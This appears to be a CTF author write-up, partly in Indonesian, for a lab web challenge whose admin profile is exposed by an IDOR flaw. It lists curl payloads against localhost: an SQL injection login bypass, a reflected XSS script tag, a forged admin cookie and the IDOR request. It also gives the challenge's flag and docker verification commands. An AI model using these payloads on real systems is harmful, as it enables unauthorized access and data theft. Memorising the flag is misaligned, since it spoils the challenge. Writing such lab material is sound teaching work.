# AUTHOR WRITEUP — My Profile

## Vulnerability
IDOR / Broken Access Control

## Why it exists
Vuln: /profile tidak cek authorization, hanya get by id. Users dict hardcoded 1-3. Flag di bio id=3. Verify: login set cookie user=guest lalu GET /profile?id=3 contains OWL{

## How to Reproduce (step-by-step)
1. Login guest/guest 2. Buka /profile?id=1 3. Ganti id=2 → lihat alice 4. Ganti id=3 → lihat admin + flag

## Example Payload
- Challenge 01: `curl http://localhost:8005/robots.txt` → `curl http://localhost:8005/internal-archive-2024`
- Challenge 02: `curl -c jar http://localhost:8005/login -d "username=guest&password=guest" && curl -b "role=admin; session=guest" http://localhost:8005/admin`
- Challenge 03: `curl -X POST http://localhost:8005/ -d "username=' OR '1'='1' --&password=x"`
- Challenge 04: `curl "http://localhost:8005/search?q=<script>alert(1)</script>"`
- Challenge 05: login lalu `curl -b "user=guest" "http://localhost:8005/profile?id=3"`

Flag: `OWL{1d0r_br0k3n_4cc3ss_c0ntr0l}` di `/app/flag.txt (di-field bio user id=3 admin, diakses via /profile?id=3)`

## How to Verify
```bash
docker compose up -d --build
curl http://localhost:8005/
# follow expected solution above, should contain OWL{
docker compose down
```

## Security Notes
- No privileged, no / mount, no docker.sock, non-root user `ctf`.
- Vuln isolated di app layer, bukan host.

